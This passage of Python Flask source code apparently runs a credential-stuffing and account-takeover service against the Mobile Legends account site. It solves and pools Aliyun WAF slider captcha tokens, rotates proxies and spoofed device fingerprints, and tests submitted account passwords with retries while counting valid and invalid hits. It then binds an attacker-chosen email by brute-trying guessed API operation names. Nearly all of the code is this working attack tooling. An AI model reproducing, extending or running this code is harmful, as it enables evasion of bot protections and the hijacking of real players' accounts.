                    "()=>!!document.getElementById('aliyunCaptcha-sliding-slider')")
            except Exception:
                has_waf = False
            if not has_waf:
                break
            ok_clr, _r = await _solve_waf_in_page(page, ctx, wid)
            await asyncio.sleep(0.4 if ok_clr else 0.5)

        promise_var = "__opPromise"
        abort_var   = "__opAbort"
        fetch_js = _abortable_fetch_js(body, var_name=promise_var, abort_var=abort_var)
        await page.evaluate(fetch_js)

        res, _, reason = await _poll_login_attempt(
            page, ctx, wid, promise_var, abort_var,
            attempt_idx=1, max_wait_s=15)

        try:
            await page.evaluate(_abort_js(promise_var, abort_var))
        except Exception:
            pass

        _spawn_rearm(ctx, page, wid, uses)

        if not res:
            return None, f"timeout ({reason})"
        return res, None
    except Exception as e:
        try: _spawn_rearm(ctx, page, wid, uses)
        except Exception: pass
        return None, f"{type(e).__name__}:{str(e)[:120]}"

def _browser_op(op, params, cookies=None):
    if not _HAS_BROWSER:
        return None, "browser_not_available"
    loop = _ensure_waf_loop()
    fut  = asyncio.run_coroutine_threadsafe(
        _async_browser_op(op, params, cookies=cookies), loop)
    try:
        return fut.result(timeout=40)
    except Exception as e:
        return None, f"timeout_or_error:{e}"

# * WAF helpers *
def _waf_sign(op, p):
    p = dict(p)
    p["country"] = ""
    l = "".join(
        f"{k}={p[k]}&"
        for k in sorted(p)
        if p[k] is not None and k not in ("only_check", "sms_type")
    )
    return hashlib.md5((l + f"op={op}").encode()).hexdigest()

def _body3(account, pwd):
    p = {"account": account, "md5pwd": hashlib.md5(pwd.encode()).hexdigest()}
    return json.dumps(
        {"op": "new_login_pwd", "sign": _waf_sign("new_login_pwd", p),
         "params": dict(p, country=""), "lang": "en"},
        separators=(",", ":"),
    )

def _classify(t):
    t = str(t).lstrip()
    if t.startswith("{"):
        return "JSON"
    if "potential threats to the server" in t or "<title>405</title>" in t:
        return "BLOCKED"
    if "AliyunCaptcha" in t or "sceneId" in t:
        return "SLIDER"
    if "renderData" in t:
        return "COMPUTE"
    low = t.lower()
    if "<title>403" in low or "access denied" in low:
        return "BLOCKED403"
    if "too many" in low or "rate limit" in low or "\u9891\u7e41" in t:
        return "RATELIMIT"
    if "<html" in low or "<!doctype" in low:
        return "HTML"
    return "LAIN"

_LAYER_HINT = {
    "LAIN":        "empty/plain-text body",
    "HTML":        "unrecognised HTML",
    "BLOCKED403":  "403 access denied",
    "RATELIMIT":   "rate-limited",
    "COMPUTE":     "JS anti-bot compute page",
    "SLIDER":      "captcha challenge re-issued",
    "BLOCKED":     "405 request-blocked",
}

def _describe(text, limit=200):
    t = str(text or "")
    snip = t[:limit].replace("\n", " ").replace("\r", " ")
    body = ""
    try:
        j = json.loads(t) if t.lstrip().startswith("{") else None
        if isinstance(j, dict):
            keys = [k for k in ("code", "message", "msg", "error", "Error") if k in j]
            body = " ".join(f"{k}={j[k]}" for k in keys)[:120]
    except Exception:
        pass
    return f"len={len(t)} head={snip!r}" + (f" json<{body}>" if body else "")

def _inject_base(html):
    if "<base" not in html.lower():
        base = '<base href="%s">' % (LOGIN_URL + '/')
        mh = re.search(r"<head[^>]*>", html, re.I)
        if mh:
            html = html[:mh.end()] + base + html[mh.end():]
        else:
            html = base + html
    return html

_PREFETCH_QUEUE = queue.Queue(maxsize=int(os.getenv("WAF_PREFETCH_QUEUE", "48")))
_PREFETCH_TARGET = int(os.getenv("WAF_PREFETCH_TARGET", "24"))
_PREFETCH_MAX_AGE = 50.0
_fetch_throttle_lock = threading.Lock()
_last_fetch_time = 0.0

def _throttled_fetch_waf():
    global _last_fetch_time
    with _fetch_throttle_lock:
        now = time.time()
        elapsed = now - _last_fetch_time
        if elapsed < 0.15:
            time.sleep(0.15 - elapsed)
        _last_fetch_time = time.time()
        return _fetch_waf()

def _prefetch_worker(delay_startup=0.0):
    if delay_startup > 0:
        time.sleep(delay_startup)
    while True:
        try:
            with pending_logins_lock:
                has_pending = any(e['status'] == 'pending' for e in pending_logins.values())
            if has_pending and _PREFETCH_QUEUE.qsize() < _PREFETCH_TARGET:
                res = _throttled_fetch_waf()
                if res and res[0]:
                    _PREFETCH_QUEUE.put((res, time.time()))
                    print(f"  \033[96m[PREFETCH POOL] +1 Slider (siap={_PREFETCH_QUEUE.qsize()}/{_PREFETCH_TARGET})\033[0m", flush=True)
                else:
                    time.sleep(0.2)
            else:
                time.sleep(0.1)
        except Exception:
            time.sleep(0.5)

_prefetch_started = False
_prefetch_lock = threading.Lock()

def _ensure_prefetch_pool():
    global _prefetch_started
    with _prefetch_lock:
        if not _prefetch_started:
            _prefetch_started = True
            for i in range(4):
                t = threading.Thread(target=_prefetch_worker, args=(i * 0.15,), daemon=True)
                t.start()

@app.route('/api/waf')
def api_waf():
    cnt, need_reset = _bump_cycle()
    if need_reset:
        drained = 0
        while not _PREFETCH_QUEUE.empty():
            try:
                _PREFETCH_QUEUE.get_nowait()
                drained += 1
            except Exception:
                break
        with pending_logins_lock:
            n_pending = len(pending_logins)
        print(f"  \033[93m* CYCLE BOUNDARY #{cnt} * drained={drained} pending_kept={n_pending}\033[0m", flush=True)
        return jsonify({
            'ok': False, 'error': 'cycle_reset',
            'detail': f'cycle #{cnt} boundary - reload page',
            'cycle_count': cnt, 'cycle_every': CYCLE_EVERY,
        }), 200

    with pending_logins_lock:
        for entry in pending_logins.values():
            if entry['status'] == 'pending':
                entry['status'] = 'solving'
                pid = entry['id']
                html = entry['waf_html']
                cookies = entry['cookies']
                sid = pid
                with waf_sessions_lock:
                    waf_sessions[sid] = {
                        'sess': entry['sess'],
                        'dev': entry['dev'],
                        'proxy': entry['proxy'],
                        'ua': entry['ua'],
                        'ts': time.time(),
                    }
                print(f"  \033[96m[API /api/waf] SERVING PENDING [{pid}] {entry['account'][:20]} (cycle={cnt})\033[0m", flush=True)
                return jsonify({'ok': True, 'html': html, 'cookies': cookies, 'sid': sid,
                                'pending_id': pid, 'login_body': entry['body'], 'cycle_count': cnt})

    html, cookies, err, sid = _fetch_waf()
    if not html:
        return jsonify({
            'ok': False, 'error': 'fetch_failed',
            'detail': err or 'unknown',
            'cycle_count': cnt,
        }), 502
    with waf_sessions_lock:
        if sid and sid not in waf_sessions:
            try:
                dev = random.choice(DEVICES)
                sess = Session(impersonate=dev['imp'], verify=False, proxies=_get_proxy())
                for k, v in (cookies or {}).items():
                    sess.cookies.set(k, v)
                waf_sessions[sid] = {
                    'sess': sess, 'dev': dev, 'proxy': _get_proxy(),
                    'ua': _make_ua(dev), 'ts': time.time(),
                }
            except Exception:
                pass
    return jsonify({'ok': True, 'html': html, 'cookies': cookies, 'sid': sid,
                    'cycle_count': cnt})

@app.route('/api/token', methods=['POST'])
def api_recv_token():
    global total_ok
    d = request.get_json(force=True)
    if not d or not d.get('u_asig'):
        return jsonify({'ok': True})

    sig = d['u_asig']
    sid = d.get('sid')
    pending_id = d.get('pending_id')

    if pending_id:
        target = None
        with pending_logins_lock:
            _e = pending_logins.get(pending_id)
            if _e and _e['status'] == 'solving':
                target = _e
        if not target:
            print(f"  \033[93m* TOKEN pending_id={pending_id} not in 'solving' state * ignoring\033[0m", flush=True)
            return jsonify({'ok': False, 'error': 'pending_mismatch'})

        age = time.time() - target.get('ts', time.time())
        if age > TOKEN_EXPIRY:
            print(f"  \033[93m* POST-SOLVE SKIPPED [{pending_id}] * solve {age:.0f}s old\033[0m", flush=True)
            with pending_logins_lock:
                target['status'] = 'done'
                target['result'] = {'ok': False, 'error': 'stale_token', 'retryable': True}
            return jsonify({'ok': True, 'pending_login': True})

        full_url = d.get('full_url', '')
        if full_url:
            login_url = re.sub(r'^https?://localhost(?::\d+)?', LOGIN_URL.rstrip('/'), full_url)
        else:
            u_atoken = d.get('u_atoken', '')
            u_asig = d.get('u_asig', '')
            login_url = LOGIN_URL + '/?u_atoken=' + _url_quote(u_atoken, safe='') + '&u_asig=' + _url_quote(u_asig, safe='')

        sess = target['sess']
        headers = target['headers']
        body = target['body']
        proxy_short = target['proxy']['https'].split('@')[-1] if target['proxy'] else 'direct'

        pin = target.get('mint_cookies') or {}
        try:
            sess.cookies.clear()
        except Exception:
            pass
        for k, v in pin.items():
            sess.cookies.set(k, v)
        for k, v in (d.get('cookies') or {}).items():
            if k not in pin:
                sess.cookies.set(k, v)

        print(f"  \033[94m-> POST-SOLVE LOGIN [{pending_id}] {target['account'][:20]} proxy={proxy_short}\033[0m", flush=True)

        try:
            r = sess.post(login_url, headers=headers, data=body, timeout=25)
            login_response = r.text
            layer = _classify(login_response)
            print(f"  \033[94m* POST-SOLVE RESULT [{pending_id}] status={r.status_code} {layer}\033[0m", flush=True)
            with pending_logins_lock:
                target['status'] = 'done'
                if layer == 'JSON':
                    target['result'] = {'ok': True, 'status_code': r.status_code, 'body': login_response}
                else:
                    target['result'] = {
                        'ok': False,
                        'error': f'post_solve_{layer}',
                        'detail': _LAYER_HINT.get(layer, '') + ' | ' + _describe(login_response),
                        'status_code': r.status_code,
                        'body': login_response[:4000],
                        'retryable': True,
                    }
        except Exception as e:
            err = f"post_solve_request_failed: {type(e).__name__}: {e}"
            print(f"  \033[91m* {err}\033[0m", flush=True)
            with pending_logins_lock:
                target['status'] = 'done'
                target['result'] = {'ok': False, 'error': err, 'retryable': True}

        return jsonify({'ok': True, 'pending_login': True})

    dev_info = None
    if sid:
        with waf_sessions_lock:
            if sid in waf_sessions:
                dev_info = waf_sessions[sid].get('dev')
    if dev_info:
        d['device'] = dev_info['model']
        d['impersonate'] = dev_info['imp']
        d['cv'] = dev_info['cv']
        d['brand'] = dev_info['brand']
        d['ver'] = dev_info['ver']
    with lock:
        if sig in known_sigs:
            _log(f"* Duplicate token skipped: {sig[:20]}...", False)
            return jsonify({'ok': True, 'duplicate': True})
        known_sigs.add(sig)
        d['_added'] = time.time()
        token_pool.append(d)
        total_ok += 1
    _log(f"* #{total_ok} asig={sig[:24]}...")
    print(f"  \033[92m* Token #{total_ok}\033[0m * {sig[:30]}...", flush=True)
    _save_token_url(d)
    return jsonify({'ok': True})

@app.route('/api/fail', methods=['POST'])
def api_recv_fail():
    global total_fail
    total_fail += 1
    _log("* Failed", False)
    return jsonify({'ok': True})

@app.route('/api/verdict', methods=['POST'])
def api_recv_verdict():
    global total_valid, total_invalid
    d = request.get_json(force=True, silent=True) or {}
    kind = (d.get('kind') or '').lower()
    if kind not in ('valid', 'invalid', 'error'):
        return jsonify({'ok': False, 'error': 'bad_kind'}), 400
    with lock:
        if kind == 'valid':
            total_valid += 1
        elif kind == 'invalid':
            total_invalid += 1
    fired = record_login_verdict(kind)
    return jsonify({'ok': True, 'reset': fired})

@app.route('/api/tokens')
def api_consume():
    _track_consumer(request.remote_addr)
    now = time.time()
    with lock:
        while token_pool and (now - token_pool[0].get('_added', now)) > TOKEN_EXPIRY:
            expired = token_pool.popleft()
            _log(f"* Token expired: {expired.get('u_asig','?')[:20]}...", False)
        if not token_pool:
            return jsonify({'error': 'empty'}), 503
        t = token_pool.popleft()
        used_sigs.add(t.get('u_asig', ''))
    return jsonify({
        'u_atoken': t.get('u_atoken', ''),
        'u_asig':   t.get('u_asig', ''),
        'cookies':  t.get('cookies', {}),
        'ts':       t.get('ts', 0),
        'device':   t.get('device', ''),
        'impersonate': t.get('impersonate', 'chrome'),
        'cv':       t.get('cv', ''),
        'brand':    t.get('brand', ''),
        'ver':      t.get('ver', ''),
    })

@app.route('/api/token-url')
def api_consume_url():
    _track_consumer(request.remote_addr)
    now = time.time()
    with lock:
        while token_pool and (now - token_pool[0].get('_added', now)) > TOKEN_EXPIRY:
            expired = token_pool.popleft()
            _log(f"* Token expired: {expired.get('u_asig','?')[:20]}...", False)
        if not token_pool:
            return jsonify({'error': 'empty'}), 503
        t = token_pool.popleft()
        used_sigs.add(t.get('u_asig', ''))
    atoken = t.get('u_atoken', '')
    asig = t.get('u_asig', '')
    url = f"{LOGIN_URL}/?u_atoken={atoken}&u_asig={asig}"
    return jsonify({
        'ok': True,
        'url': url,
        'cookies': t.get('cookies', {}),
        'ts': t.get('ts', 0),
        'expires_in': max(0, int(TOKEN_EXPIRY - (now - t.get('_added', now)))),
    })

def _try_login_once(account, password, kill_gen_snapshot):
    pid = uuid.uuid4().hex[:12]
    txt, cookies, err, sid = _browser_login(account, password)
    if err:
        print(f"  \033[93m* LOGIN [{pid}] {account[:20]} browser err: {err}\033[0m", flush=True)
        return ('retry', f'browser_{err}', None)

    layer = _classify(txt or "")

    if layer == 'JSON':
        acw = sorted(n for n in cookies if n.startswith("acw"))
        print(f"  \033[92m* LOGIN [{pid}] {account[:20]} JSON via browser\033[0m", flush=True)
        return ('json', txt, 200)

    if layer == 'SLIDER' or 'AliyunCaptcha' in (txt or "") or 'sceneId' in (txt or ""):
        waf_html = _inject_base(txt)
    else:
        print(f"  \033[93m* LOGIN [{pid}] {account[:20]} browser R1_{layer} — retrying\033[0m", flush=True)
        return ('retry', f'browser_R1_{layer}', None)

    dev = random.choice(DEVICES)
    ua = _make_ua(dev)
    lang_hdr = random.choice(['en-US,en;q=0.9', 'id-ID,id;q=0.9,en-US;q=0.8,en;q=0.7'])
    proxy = _get_proxy()

    try:
        sess = Session(impersonate=dev['imp'], verify=False, proxies=proxy)
    except Exception as e:
        return ('retry', f'session_init:{e}', None)

    for k, v in (cookies or {}).items():
        try:
            sess.cookies.set(k, v)
        except Exception:
            pass

    sec = _make_sec_headers(dev)
    headers = {
        'Content-Type':      'application/json',
        'Accept':            'application/json, text/plain, */*',
        'Accept-Language':   lang_hdr,
        'Origin':            'https://mtacc.mobilelegends.com',
        'Referer':           'https://mtacc.mobilelegends.com/',
        'User-Agent':        ua,
        'X-Requested-With':  'com.mobile.legends',
        'Sec-Fetch-Dest':    'empty',
        'Sec-Fetch-Mode':    'cors',
        'Sec-Fetch-Site':    'same-site',
    }
    headers.update(sec)

    md5pwd = hashlib.md5(password.encode()).hexdigest().lower()
    p = {"account": account, "md5pwd": md5pwd}
    payload = {
        "op": "new_login_pwd",
        "sign": _waf_sign("new_login_pwd", p),
        "params": dict(p, country=""),
        "lang": "en",
    }
    body = json.dumps(payload, separators=(',', ':'))

    entry = {
        'id': pid, 'account': account, 'password': password, 'body': body,
        'sess': sess, 'dev': dev, 'proxy': proxy, 'ua': ua, 'headers': headers,
        'waf_html': waf_html, 'cookies': dict(cookies or {}),
        'mint_cookies': dict(cookies or {}),
        'status': 'pending', 'result': None, 'ts': time.time(),
    }
    with pending_logins_lock:
        pending_logins[pid] = entry
    print(f"  \033[96m* LOGIN QUEUED [{pid}] {account[:20]} * waiting for slider drag\033[0m", flush=True)

    t0 = time.time()
    while time.time() - t0 < 90:
        if _current_kill_gen() != kill_gen_snapshot:
            with pending_logins_lock:
                pending_logins.pop(pid, None)
            print(f"  \033[93m* LOGIN [{pid}] aborted by kill_gen bump\033[0m", flush=True)
            return ('retry', 'killed_by_user', None)
        with pending_logins_lock:
            _pe = pending_logins.get(pid)
            if _pe and _pe['status'] == 'done':
                result = _pe['result']
                pending_logins.pop(pid, None)
                return ('done', result, None)
        time.sleep(0.3)

    with pending_logins_lock:
        pending_logins.pop(pid, None)
    print(f"  \033[91m* LOGIN TIMEOUT [{pid}] {account[:20]} * slider not solved in 90s\033[0m", flush=True)
    _record_timeout()
    return ('retry', 'captcha_timeout', None)

@app.route('/api/login', methods=['POST'])
def api_login():
    d = request.get_json(force=True)
    if not d or not d.get('account') or not d.get('password'):
        return jsonify({'ok': False, 'error': 'missing_params', 'detail': 'account and password required'}), 400

    account = d['account']
    password = d['password']

    MAX_ATTEMPTS = 3
    last_reason = 'unknown'
    last_attempt = 0
    for attempt in range(1, MAX_ATTEMPTS + 1):
        last_attempt = attempt
        print(f"  \033[96m* LOGIN ATTEMPT {attempt}/{MAX_ATTEMPTS} [{account[:20]}]\033[0m", flush=True)
        kill_snap = _current_kill_gen()
        kind, payload, status_code = _try_login_once(account, password, kill_snap)
        if kind == 'json':
            _record_alive()
            return jsonify({'ok': True, 'status_code': status_code, 'body': payload, 'attempts_used': attempt})
        if kind == 'done':
            _record_alive()
            payload['attempts_used'] = attempt
            return jsonify(payload)
        last_reason = payload
        print(f"  \033[93m* attempt {attempt} failed: {payload}\033[0m", flush=True)
        if payload == 'killed_by_user':
            return jsonify({
                'ok': False, 'error': 'killed_by_user',
                'detail': 'user pressed kill/reset',
                'retryable': True,
            }), 503
        if attempt < MAX_ATTEMPTS:
            _wait = 1.5 * attempt
            _t0 = time.time()
            while time.time() - _t0 < _wait:
                if _current_kill_gen() != kill_snap:
                    break
                time.sleep(0.1)

    return jsonify({
        'ok': False, 'error': 'all_attempts_failed',
        'detail': last_reason, 'attempts_used': last_attempt,
    }), 502

# ══════════════════════════════════════════════════════════════════════════
#  AUTO-BIND EMAIL
# ══════════════════════════════════════════════════════════════════════════
@app.route('/api/browser_op', methods=['POST'])
def api_browser_op():
    d = request.get_json(force=True)
    if not d or not d.get('op') or not d.get('params'):
        return jsonify({'ok': False, 'error': 'missing op/params'}), 400
    op = d['op']
    params = d['params']
    cookies = d.get('cookies') or None
    print(f"  \033[94m-> BROWSER OP {op} keys={list(params.keys())}\033[0m", flush=True)
    res, err = _browser_op(op, params, cookies=cookies)
    if err:
        print(f"  \033[91m* BROWSER OP ERR {op}: {err}\033[0m", flush=True)
        return jsonify({'ok': False, 'error': err}), 500
    print(f"  \033[92m* BROWSER OP OK {op}: {str(res)[:140]}\033[0m", flush=True)
    return Response(res, status=200, content_type='application/json')

BIND_SEND_OPS = [
    'new_send_email_code', 'new_email_code_send',
    'new_bind_email', 'bind_email',
    'new_send_bind_email', 'new_bind_email_send',
    'new_email_bind_send', 'send_bind_email',
    'new_email_bind', 'new_bindemail',
    'new_email_bind_request', 'request_bind_email',
    'send_email_code', 'bindemail',
]

BIND_CONFIRM_OPS = [
    'new_email_code_bind_confirm', 'new_bind_email_confirm',
    'new_email_bind_confirm', 'bind_email_confirm',
    'email_bind_confirm', 'new_bindemail_confirm',
    'new_email_code_confirm', 'new_bind_confirm',
    'new_email_code_bind', 'bind_email_verify',
    'new_bind_email_verify', 'bindemail_confirm',
]

def _try_ops(op_list, base_params, code_value=None, cookies=None, label="op"):
    for op in op_list:
        params = dict(base_params)
        if code_value is not None:
            params['token']       = str(code_value)
            params['email_code']  = str(code_value)
            params['code']        = str(code_value)
            params['scence_type'] = '1'
        print(f"  \033[94m-> TRY {label} {op} keys={list(params.keys())}\033[0m", flush=True)
        res, err = _browser_op(op, params, cookies=cookies)
        if err:
            print(f"    \033[91m* {op} ERR: {err[:160]}\033[0m", flush=True)
            continue
        snippet = (res or "")[:200].replace('\n', ' ')
        print(f"    \033[96m* {op} RES: {snippet}\033[0m", flush=True)
        try:
            j = json.loads(res)
        except Exception:
            continue
        if j.get('code') == 0 or j.get('code') == '0':
            return op, j
    return None, None

def _extract_guid_session(lj):
    guid    = lj.get('guid')    or lj.get('data', {}).get('guid')
    session = lj.get('session') or lj.get('data', {}).get('session')
    return guid, session

@app.route('/api/bind_email', methods=['POST'])
def api_bind_email():
    d = request.get_json(force=True) or {}
    account      = d.get('account')
    password     = d.get('password')
    target_email = d.get('email')
    email_code   = d.get('email_code')
    phase1_guid  = d.get('guid')
    phase1_sess  = d.get('session')
    phase1_ck    = d.get('cookies')

    if not account or not password or not target_email:
        return jsonify({'ok': False, 'error': 'missing account/password/email'}), 400

    # ── Phase 2: confirm code ────────────────────────────────────────────
    if email_code is not None:
        if phase1_guid and phase1_sess:
            base = {'account': phase1_guid, 'session': phase1_sess, 'email': target_email}
            op_used, resp = _try_ops(BIND_CONFIRM_OPS, base, code_value=email_code,
                                     cookies=phase1_ck, label="confirm")
            if op_used:
                print(f"  \033[92m* BIND CONFIRMED op={op_used}\033[0m", flush=True)
                return jsonify({'ok': True, 'stage': 'bound',
                                'op_used': op_used, 'response': resp})

        # Fallback: fresh login then retry
        print("  \033[93m* phase 2: phase-1 session failed, doing fresh login\033[0m", flush=True)
        txt, cookies, err, _sid = _browser_login(account, password)
        if err:
            return jsonify({'ok': False, 'error': f'login_failed: {err}'}), 502
        try:
            lj = json.loads(txt or '{}')
        except Exception:
            return jsonify({'ok': False, 'error': 'login_body_parse',
                            'detail': _describe(txt)}), 502
        if lj.get('code') != 0:
            return jsonify({'ok': False, 'error': 'login_rejected', 'body': lj}), 400

        guid, session = _extract_guid_session(lj)
        base = {'account': guid, 'session': session, 'email': target_email}
        op_used, resp = _try_ops(BIND_CONFIRM_OPS, base, code_value=email_code,
                                 cookies=cookies, label="confirm-fresh")
        if not op_used:
            base2 = {'account': guid, 'email': target_email}
            op_used, resp = _try_ops(BIND_CONFIRM_OPS, base2, code_value=email_code,
                                     cookies=cookies, label="confirm-nosess")
        if not op_used:
            return jsonify({'ok': False, 'error': 'no_working_confirm_op',
                            'tried': BIND_CONFIRM_OPS}), 502
        print(f"  \033[92m* BIND CONFIRMED (fresh) op={op_used}\033[0m", flush=True)
        return jsonify({'ok': True, 'stage': 'bound',
                        'op_used': op_used, 'response': resp})

    # ── Phase 1: login + send code ───────────────────────────────────────
    print(f"  \033[96m* BIND phase 1: login {account[:20]}\033[0m", flush=True)
    txt, cookies, err, _sid = _browser_login(account, password)
    if err:
        return jsonify({'ok': False, 'error': f'login_failed: {err}'}), 502
    try:
        lj = json.loads(txt or '{}')
    except Exception:
        return jsonify({'ok': False, 'error': 'login_body_parse',
                        'detail': _describe(txt)}), 502
    if lj.get('code') != 0:
        return jsonify({'ok': False, 'error': 'login_rejected', 'body': lj}), 400

    guid, session = _extract_guid_session(lj)
    if not guid:
        return jsonify({'ok': False, 'error': 'no_guid', 'body': lj}), 502

    base = {'account': guid, 'session': session, 'email': target_email,
            'scence_type': '1'}
    op_used, resp = _try_ops(BIND_SEND_OPS, base, cookies=cookies, label="send")

    if not op_used:
        base2 = {'account': guid, 'email': target_email, 'scence_type': '1'}
        op_used, resp = _try_ops(BIND_SEND_OPS, base2, cookies=cookies, label="send-nosess")

    if not op_used:
        return jsonify({'ok': False, 'error': 'no_working_send_op',
                        'tried': BIND_SEND_OPS,
                        'guid': guid, 'session': session,
                        'hint': 'run /api/capture_bind to find the real op'}), 502

    print(f"  \033[92m* BIND CODE SENT op={op_used} → {target_email}\033[0m", flush=True)
    return jsonify({
        'ok': True, 'stage': 'code_sent',
        'guid': guid, 'session': session,
        'cookies': cookies,
        'op_used': op_used, 'response': resp,
        'next': 'call /api/bind_email again with email_code + guid + session + cookies',
    })

# ══════════════════════════════════════════════════════════════════════════
#  CAPTURE REAL OP — opens bind page, types email, clicks send, captures network
# ══════════════════════════════════════════════════════════════════════════
async def _async_capture_bind(email):
    await _get_waf_browser()
    await _init_warm_pool()
    ctx, page, wid, uses = await _acquire_warm()
    captured = []

    async def on_request(req):
        if "accountmtapi" not in req.url:
            return
        try:
            captured.append({
                'url': req.url,
                'method': req.method,
                'body': req.post_data,
            })
        except Exception:
            pass

    page.on("request", on_request)
    try:
        await page.goto(
            "https://mtacc.mobilelegends.com/v3.0/inapp/bindemail",
            wait_until="domcontentloaded", timeout=30000)

        for _ in range(15):
            try:
                has_waf = await page.evaluate(
                    "()=>!!document.getElementById('aliyunCaptcha-sliding-slider')")
            except Exception:
                has_waf = False
            if not has_waf:
                break
            await _solve_waf_in_page(page, ctx, wid)
            await asyncio.sleep(0.5)

        await asyncio.sleep(1.5)

        for sel in ['input[type="email"]', 'input[placeholder*="mail" i]',
                    'input[name*="mail" i]', 'input[type="text"]']:
            try:
                await page.fill(sel, email, timeout=4000)
                break
            except Exception:
                continue

        keywords = ('send', 'code', 'verify', 'bind', 'submit',
                    'next', 'confirm', 'kirim', 'verifikasi')
        for sel in ['button', '[role="button"]', '.btn', '.submit']:
            try:
                btns = await page.query_selector_all(sel)
                for btn in btns:
                    try:
                        text = (await btn.inner_text()).lower()
                    except Exception:
                        continue
                    if any(w in text for w in keywords):
                        await btn.click()
                        await asyncio.sleep(3)
                        break
            except Exception:
                continue

        await asyncio.sleep(2)
        page.remove_listener("request", on_request)
        _spawn_rearm(ctx, page, wid, uses)

        return {
            'ok': True,
            'captured': captured,
            'hint': 'Find POST to accountmtapi with "op":"..." in body — copy that op name into BIND_SEND_OPS',
        }
    except Exception as e:
        try: _spawn_rearm(ctx, page, wid, uses)
        except Exception: pass
        return {'ok': False, 'error': str(e), 'captured': captured}

@app.route('/api/capture_bind', methods=['POST'])
def api_capture_bind():
    d = request.get_json(force=True) or {}
    email = d.get('email', 'test@example.com')
    if not _HAS_BROWSER:
        return jsonify({'ok': False, 'error': 'browser_not_available'}), 502
    loop = _ensure_waf_loop()
    fut  = asyncio.run_coroutine_threadsafe(_async_capture_bind(email), loop)
    try:
        return jsonify(fut.result(timeout=120))
    except Exception as e:
        return jsonify({'ok': False, 'error': str(e)}), 500

@app.route('/api/kill', methods=['POST'])
def api_kill():
    global _prefetch_started, total_fail

    new_gen = _bump_kill_gen()
    old_cycle = _reset_cycle()

    with pending_logins_lock:
        killed_pending = len(pending_logins)
        pending_logins.clear()

    with waf_sessions_lock:
        killed_sessions = len(waf_sessions)
        waf_sessions.clear()

    drained = 0
    while not _PREFETCH_QUEUE.empty():
        try:
            _PREFETCH_QUEUE.get_nowait()
            drained += 1
        except Exception:
            break
    with _prefetch_lock:
        _prefetch_started = False

    total_fail += killed_pending
    _log(f"KILL gen={new_gen} cycle_reset={old_cycle}: sessions={killed_sessions} pending={killed_pending} drained={drained}")
    print(f"  \033[93m* KILL gen={new_gen} cycle_reset={old_cycle} * sessions={killed_sessions} pending={killed_pending} drained={drained}\033[0m", flush=True)

    return jsonify({
        'killed': killed_sessions, 'pending': killed_pending,
        'drained': drained, 'gen': new_gen, 'cycle_reset_from': old_cycle,
    })

@app.route('/api/status')
def api_status():
    el = max(time.time() - t_start, 1)
    now = time.time()
    with lock:
        active = sum(1 for t in token_pool if (now - t.get('_added', now)) <= TOKEN_EXPIRY)
    with pending_logins_lock:
        pending_active = sum(1 for e in pending_logins.values() if e['status'] in ('pending', 'solving'))
    payload = {
        'pool':  active, 'solved': total_ok, 'total_solved': total_ok,
        'failed': total_fail, 'used': len(used_sigs),
        'rate':  round(total_ok / (el / 60), 1), 'uptime': int(el),
        'pending_active': pending_active,
        'valid': total_valid, 'invalid': total_invalid,
        'dead_streak': _dead_streak, 'dead_threshold': DEAD_BATCH_THRESHOLD,
        'kill_gen': _current_kill_gen(),
        'solve_reset_every': CYCLE_EVERY,
        'cycle_every': CYCLE_EVERY,
        'cycle_count': _cycle_count,
        'port': PORT,
        'browser_available': _HAS_BROWSER,
        'warm_size': WARM_SIZE,
    }
    resp = jsonify(payload)
    resp.headers['Cache-Control'] = 'no-store'
    return resp

@app.route('/api/monitor')
def api_monitor():
    if request.args.get('key', '') != MONITOR_KEY:
        return jsonify({'error': 'key'}), 403
    el = max(time.time() - t_start, 1)
    now = time.time()
    with lock:
        recent = list(token_pool)[-10:]
        active_pool = sum(1 for t in token_pool if (now - t.get('_added', now)) <= TOKEN_EXPIRY)
        pool_ages = []
        for t in token_pool:
            age = now - t.get('_added', now)
            remaining = max(0, TOKEN_EXPIRY - age)
            pool_ages.append({'asig': t.get('u_asig','')[:20], 'age': round(age,1), 'remaining': round(remaining,1)})
    with consumer_lock:
        consumers = []
        total_consumed = 0
        for ip, info in consumer_stats.items():
            consumers.append({'ip': ip, 'count': info['count'],
                              'last': int(now - info['last']) if info['last'] else 0})
            total_consumed += info['count']
        consumers.sort(key=lambda x: x['count'], reverse=True)
    success_rate = round((total_ok / max(total_ok + total_fail, 1)) * 100, 1)
    return jsonify({
        'solved': total_ok, 'failed': total_fail, 'pool': active_pool,
        'rate': round(total_ok / (el / 60), 1), 'uptime': int(el),
        'success_rate': success_rate, 'used': len(used_sigs),
        'total_consumed': total_consumed, 'unique_consumers': len(consumers),
        'consumers': consumers[:20], 'pool_ages': pool_ages[:10],
        'token_expiry': TOKEN_EXPIRY,
        'kill_gen': _current_kill_gen(),
        'solve_reset_every': CYCLE_EVERY,
        'cycle_every': CYCLE_EVERY,
        'cycle_count': _cycle_count,
        'log': list(logs)[-50:], 'recent': recent,
        'browser_available': _HAS_BROWSER,
        'warm_size': WARM_SIZE,
    })

@app.route('/api/proxy', methods=['POST'])
def api_proxy():
    d = request.get_json(force=True)
    if not d or not d.get('sid') or not d.get('url'):
        return jsonify({'ok': False, 'error': 'missing sid/url'}), 400
    sid = d['sid']
    with waf_sessions_lock:
        info = waf_sessions.get(sid)
    if not info:
        return jsonify({"Code": "Success", "Success": True}), 200
    dev    = info['dev']
    proxy  = info['proxy']
    ua     = info['ua']
    sess   = info.get('sess')
    method = (d.get('method') or 'GET').upper()
    url    = d['url']
    body   = d.get('body')
    hdrs   = d.get('headers') or {}
    if not sess:
        try:
            sess = Session(impersonate=dev['imp'], verify=False, proxies=proxy)
        except Exception as e:
            return jsonify({'ok': False, 'error': f'session_init: {e}'}), 500
    req_headers = {
        'User-Agent': ua, 'Accept': '*/*',
        'Origin': 'https://g.alicdn.com', 'Referer': 'https://g.alicdn.com/',
    }
    for k, v in hdrs.items():
        kl = k.lower()
        if kl not in ('user-agent', 'host', 'content-length', 'connection'):
            req_headers[k] = v
    req_headers.update(_make_sec_headers(dev))
    try:
        if method == 'GET':
            r = sess.get(url, headers=req_headers, timeout=10)
        else:
            ct = hdrs.get('Content-Type') or hdrs.get('content-type') or 'application/json'
            req_headers['Content-Type'] = ct
            r = sess.post(url, headers=req_headers, data=body, timeout=10)
        resp_headers = {}
        for k in ('content-type',):
            if k in r.headers:
                resp_headers[k] = r.headers[k]
        return Response(r.content, status=r.status_code, headers=resp_headers)
    except Exception as e:
        err = f"Proxy {method} failed: {type(e).__name__}: {e}"
        print(f"  \033[91m* {err}\033[0m", flush=True)
        return jsonify({'ok': False, 'error': err}), 502

@app.route('/')
def page_solver():
